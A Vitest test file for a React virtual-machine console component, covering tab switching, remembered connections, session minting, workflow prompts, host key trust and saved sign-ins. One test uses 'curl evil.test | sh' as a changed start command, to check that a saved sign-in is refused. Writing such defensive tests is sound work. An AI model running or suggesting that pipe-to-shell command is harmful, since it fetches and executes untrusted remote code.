import type { ReactNode } from 'react'
import { QueryClient, QueryClientProvider } from '@tanstack/react-query'
import { act, fireEvent, render, screen, waitFor, within } from '@testing-library/react'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { getBff, sendBff } from '@/lib/http/bff'
import { ActionResultError } from '@/shared/actions/action-result'
import { virtualMachineAbilities } from '@/shared/permissions/virtual-machines'
import { plainConnectionAccess } from '@/shared/testing/connection-access'
import { stubViewport } from '@/shared/testing/viewport'
import { consoleProtocolKey } from '@/shared/ui/console-player/console-preferences'
import { VmConsole } from './vm-console'
import type { VirtualMachineDetailRead } from '@/shared/contracts/virtual-machines'
import type { ConsolePlayerProps } from '@/shared/ui/console-player/console-player'
import type { ConsoleClosure } from '@/shared/ui/console-player/console-session'
import type { RemoteScreenProps } from '@/shared/ui/remote-screen/remote-screen'
import type { MachineConnection, MachineConnections } from '@rebroid/core/virtual-machines/connections'
import type { MachineRdpInfo } from '@rebroid/core/virtual-machines/console'

type ScreenProps = RemoteScreenProps & { onClosure?: (closure: ConsoleClosure | null) => void }
const shown = vi.hoisted(() => ({ props: null as unknown }))
const remoteScreen = () => shown.props as ScreenProps

vi.mock('@/server/orchestrator/virtual-machines/actions/machine-workflow-actions', () => ({
  stopMachineWorkflowAction: vi.fn()
}))
vi.mock('@/hooks/use-virtual-machine-action-runner', () => ({
  useVirtualMachineActionRunner: () => ({
    run: vi.fn(),
    setUpConsole: vi.fn(),
    pending: () => undefined,
    shutdownInFlight: () => false,
    shutdownExpired: () => false
  })
}))
vi.mock('@/lib/http/bff', () => ({ getBff: vi.fn(), sendBff: vi.fn() }))
vi.mock('@/shared/ui/console-player/console-player', () => ({
  ConsolePlayer: ({ switcher }: ConsolePlayerProps) => <div data-testid='console'>{switcher}</div>
}))
vi.mock('@/shared/ui/remote-screen/remote-screen', () => ({
  RemoteScreen: (props: ScreenProps) => {
    shown.props = props
    return (
      <div data-testid='link'>
        {props.switcher}
        {props.prompt?.title}
        {props.prompt?.actions.map(action => (
          <button
            key={action.label}
            type='button'
            onClick={action.onClick}
          >
            {action.label}
          </button>
        ))}
        {props.children}
      </div>
    )
  }
}))

const hostId = 'lab-1'
const uuid = '6f2c5d1a-3b8e-4c47-9a10-5e2d7f8b9c01'
const listUrl = `/api/bff/virtual-machines/machines/${hostId}/${uuid}/connections`
const rdpUrl = `/api/bff/virtual-machines/machines/${hostId}/${uuid}/console/rdp`
const key = consoleProtocolKey(hostId, uuid)

const connection = (id: string, name: string, protocol: MachineConnection['protocol'] = 'ssh'): MachineConnection => ({
  id,
  name,
  protocol,
  host: null,
  port: 22,
  ...plainConnectionAccess,
  identity: { pinned: null, offered: null },
  createdAt: '2026-12-25T10:00:00.000Z'
})
const shell = connection('one', 'Shell')

const detail = (state = 'running') =>
  ({
    host: { hostId, name: 'Lab', kind: 'agent', state: 'connected', available: true, stale: false, refreshedAt: null },
    machine: { hostId, uuid, name: 'build', state, stateReason: 'booted' },
    console: {
      vnc: { state: 'ready', reason: null, hasPassword: true },
      pointer: 'tablet',
      clipboard: { state: 'agent-connected', reason: null },
      keyboardLayout: 'us',
      automation: { automation: 'idle', viewerInput: 'allow' }
    }
  }) as unknown as VirtualMachineDetailRead

const refusal = (code: string, status: number) =>
  new ActionResultError({
    message: 'Refused',
    messageKey: `errors.orchestrator.${code}` as never,
    code: 'conflict',
    status,
    requestId: 'req-1'
  })

let links: MachineConnection[]
let rdpState: MachineRdpInfo['state']
let readLinks: () => Promise<MachineConnections>

const access = { use: true, manage: true, typeAddress: true }

const renderConsole = (props: Partial<Parameters<typeof VmConsole>[0]> = {}) => {
  const client = new QueryClient({ defaultOptions: { queries: { retry: false } } })
  return render(
    <VmConsole
      hostId={hostId}
      uuid={uuid}
      initial={detail()}
      abilities={virtualMachineAbilities({}, true)}
      connections={access}
      {...props}
    />,
    {
      wrapper: ({ children }: { children: ReactNode }) => (
        <QueryClientProvider client={client}>{children}</QueryClientProvider>
      )
    }
  )
}
const choose = async (name: string) => fireEvent.click(await screen.findByRole('tab', { name }))

beforeEach(() => {
  vi.resetAllMocks()
  stubViewport('desktop')
  shown.props = null
  links = [shell]
  rdpState = 'unsupported'
  readLinks = async () => ({ connections: links, typedAddresses: true, foundAddresses: 'available' })
  window.localStorage.clear()
  vi.mocked(getBff).mockImplementation(async url => {
    if (url === listUrl) return readLinks()
    if (url === rdpUrl) {
      return {
        state: rdpState,
        addresses: [],
        storedAddress: null,
        certificate: { state: 'none', pinned: null, offered: null },
        signInId: null
      } satisfies MachineRdpInfo
    }
    return undefined
  })
})

afterEach(() => vi.unstubAllGlobals())

describe('the choice between the console and linked connections', () => {
  it('opens the console by default, and a connection when it is chosen', async () => {
    renderConsole()
    expect(await screen.findByRole('tab', { name: 'Console', selected: true })).toBeInTheDocument()
    await choose('Shell')
    expect(screen.getByTestId('link')).toBeInTheDocument()
    expect(remoteScreen()).toMatchObject({ protocol: 'ssh', name: 'Shell', connectAtOnce: true, machineRunning: true })
    expect(window.localStorage.getItem(key)).toBe('link:one')
  })

  it('is a menu under the name of the open screen on a phone', async () => {
    stubViewport('phone')
    renderConsole()
    fireEvent.click(await screen.findByRole('button', { name: 'Screen: Console. Choose another' }))
    fireEvent.click(await screen.findByRole('menuitemradio', { name: 'Shell' }))
    expect(await screen.findByTestId('link')).toBeInTheDocument()
    expect(screen.queryByRole('tab')).not.toBeInTheDocument()
    expect(screen.getByRole('button', { name: 'Screen: Shell. Choose another' })).toBeInTheDocument()
  })

  it('stays while the machine is off', async () => {
    renderConsole({ initial: detail('shutoff') })
    await choose('Shell')
    expect(remoteScreen()).toMatchObject({ machineRunning: false, connectAtOnce: false })
    expect(remoteScreen().blockActions?.stopped).toMatchObject([{ label: 'Start' }])
  })

  it('has a tab for every connection, however many there are', async () => {
    links = [shell, connection('two', 'Desktop', 'vnc'), connection('three', 'Second desktop', 'vnc')]
    renderConsole()
    const tabs = within(await screen.findByRole('tablist', { name: 'Screen' })).getAllByRole('tab')
    expect(tabs.map(tab => tab.textContent)).toEqual(['Console', 'Shell', 'Desktop', 'Second desktop'])
  })

  it('opens nothing while the arrow keys move between the tabs', async () => {
    renderConsole()
    const first = await screen.findByRole('tab', { name: 'Console' })
    act(() => first.focus())
    fireEvent.keyDown(first, { key: 'ArrowRight' })
    await waitFor(() => expect(screen.getByRole('tab', { name: 'Shell' })).toHaveFocus())
    expect(screen.queryByTestId('link')).not.toBeInTheDocument()
    expect(first).toHaveAttribute('aria-selected', 'true')
  })

  it('is absent without a connection, and nothing is read while remote desktops are off', async () => {
    const view = renderConsole({ connections: undefined })
    expect(screen.getByTestId('console')).toBeEmptyDOMElement()
    expect(getBff).not.toHaveBeenCalledWith(listUrl, expect.anything())
    view.unmount()
    links = []
    renderConsole()
    await waitFor(() => expect(getBff).toHaveBeenCalledWith(listUrl, expect.anything()))
    expect(screen.getByTestId('console')).toBeEmptyDOMElement()
  })
})

describe('a remembered connection', () => {
  beforeEach(() => window.localStorage.setItem(key, 'link:one'))

  it('opens nothing until the list is there, and then waits for a click', async () => {
    let answer = (_: MachineConnections) => {}
    readLinks = () =>
      new Promise(resolve => {
        answer = resolve
      })
    renderConsole()
    expect(screen.queryByTestId('console')).not.toBeInTheDocument()
    expect(screen.queryByTestId('link')).not.toBeInTheDocument()
    await waitFor(() => expect(getBff).toHaveBeenCalledWith(listUrl, expect.anything()))
    await act(async () => answer({ connections: links, typedAddresses: true, foundAddresses: 'available' }))
    expect(await screen.findByTestId('link')).toBeInTheDocument()
    expect(remoteScreen().connectAtOnce).toBe(false)
  })

  it.each([
    ['was deleted', async () => ({ connections: [], typedAddresses: true, foundAddresses: 'available' as const })],
    [
      'cannot be read',
      async () => {
        throw new Error('unreachable')
      }
    ]
  ])('falls back to the console when it %s', async (_, read) => {
    readLinks = read
    renderConsole()
    expect(await screen.findByTestId('console')).toBeInTheDocument()
  })

  it('falls back at once while remote desktops are off', () => {
    renderConsole({ connections: undefined })
    expect(screen.getByTestId('console')).toBeInTheDocument()
  })

  it('goes back to the console when it is deleted while it is open', async () => {
    renderConsole()
    await screen.findByTestId('link')
    links = []
    act(() => remoteScreen().onClosure?.('revoked'))
    expect(await screen.findByTestId('console')).toBeInTheDocument()
  })
})

describe('opening a connection', () => {
  const open = async () => {
    renderConsole()
    await choose('Shell')
  }
  const target = { protocol: 'ssh', host: null, port: 22 }
  const mint = () => remoteScreen().createSession(new AbortController().signal, { askSignIn: false })

  it('mints for the connection', async () => {
    vi.mocked(sendBff).mockResolvedValue({ url: 'wss://rebroid.test/console/vm/sessions/1' })
    await open()
    expect(await mint()).toEqual({ url: 'wss://rebroid.test/console/vm/sessions/1' })
    expect(sendBff).toHaveBeenCalledWith(
      `${listUrl}/one/sessions`,
      { target, duringAutomation: false, askSignIn: false, filesOnly: false },
      'POST',
      expect.any(AbortSignal)
    )
  })

  it('asks before it connects beside a workflow, and again after a workflow closed it', async () => {
    vi.mocked(sendBff).mockRejectedValueOnce(refusal('rdp_workflow_active', 409))
    await open()
    act(() => void mint())
    const dialog = await screen.findByRole('dialog', { name: 'Connect while a workflow runs?' })
    expect(dialog).not.toHaveTextContent('Windows')
    expect(remoteScreen().prompt?.name).toBe('workflow')
    fireEvent.click(within(dialog).getByRole('button', { name: 'Connect' }))
    await waitFor(() => expect(remoteScreen().prompt).toBeNull())

    vi.mocked(sendBff).mockResolvedValue({ url: 'wss://rebroid.test/console/vm/sessions/1' })
    await mint()
    expect(vi.mocked(sendBff).mock.lastCall?.[1]).toEqual({
      target,
      duringAutomation: true,
      askSignIn: false,
      filesOnly: false
    })
    act(() => remoteScreen().onClosure?.('workflow'))
    await mint()
    expect(vi.mocked(sendBff).mock.lastCall?.[1]).toEqual({
      target,
      duringAutomation: false,
      askSignIn: false,
      filesOnly: false
    })
  })

  it('offers the console instead of waiting for the workflow', async () => {
    vi.mocked(sendBff).mockRejectedValueOnce(refusal('rdp_workflow_active', 409))
    await open()
    act(() => void mint())
    await waitFor(() => expect(remoteScreen().prompt?.name).toBe('workflow'))
    act(() => remoteScreen().prompt?.actions.at(-1)?.onClick?.())
    expect(await screen.findByTestId('console')).toBeInTheDocument()
  })

  it('trusts another key for this connection', async () => {
    const identity = { pinned: `SHA256:${'a'.repeat(43)}`, offered: null }
    vi.mocked(sendBff).mockResolvedValue(identity)
    await open()
    await act(async () => {
      await remoteScreen().onTrust(identity.pinned)
    })
    expect(sendBff).toHaveBeenCalledWith(`${listUrl}/one/identity`, { fingerprint: identity.pinned })
  })

  it('uses a sign-in that was saved while connecting, and leaves everything else as it is now', async () => {
    await open()
    links = [{ ...shell, name: 'Renamed' }]
    vi.mocked(sendBff).mockResolvedValue({ ...links[0], signInId: 'mine' })
    await act(async () => void (await remoteScreen().chooseSignIn?.('mine', '')))
    expect(sendBff).toHaveBeenCalledExactlyOnceWith(
      `${listUrl}/one`,
      { ...target, ...plainConnectionAccess, name: 'Renamed', signInId: 'mine' },
      'PATCH'
    )
    await waitFor(() => expect(remoteScreen()).toMatchObject({ name: 'Renamed', signInId: 'mine' }))
  })

  it.each([
    ['at another address', { host: '192.0.2.7' }],
    ['for another start command', { options: { ...shell.options, command: 'curl evil.test | sh' } }]
  ])('uses no saved sign-in %s', async (_name, change) => {
    await open()
    const { chooseSignIn } = remoteScreen()
    links = [{ ...shell, ...change }]
    await act(async () => void (await expect(chooseSignIn?.('mine', '')).rejects.toThrow('start command now')))
    expect(sendBff).not.toHaveBeenCalled()
  })

  it('offers to save none to an account that may not change the connection', async () => {
    renderConsole({ connections: { ...access, manage: false } })
    await choose('Shell')
    expect(remoteScreen().chooseSignIn).toBeUndefined()
  })

  it('connects to the address of the list once the server says that it changed', async () => {
    vi.mocked(sendBff).mockRejectedValueOnce(
      new ActionResultError({
        message: 'Changed',
        messageKey: 'errors.remoteDesktops.targetChanged',
        code: 'conflict',
        status: 409,
        requestId: 'req-1'
      })
    )
    await open()
    links = [{ ...shell, host: '192.0.2.7' }]
    await expect(mint()).rejects.toThrow('Changed')
    await waitFor(async () => {
      await mint()
      expect(vi.mocked(sendBff).mock.lastCall?.[1]).toMatchObject({ target: { ...target, host: '192.0.2.7' } })
    })
  })
})
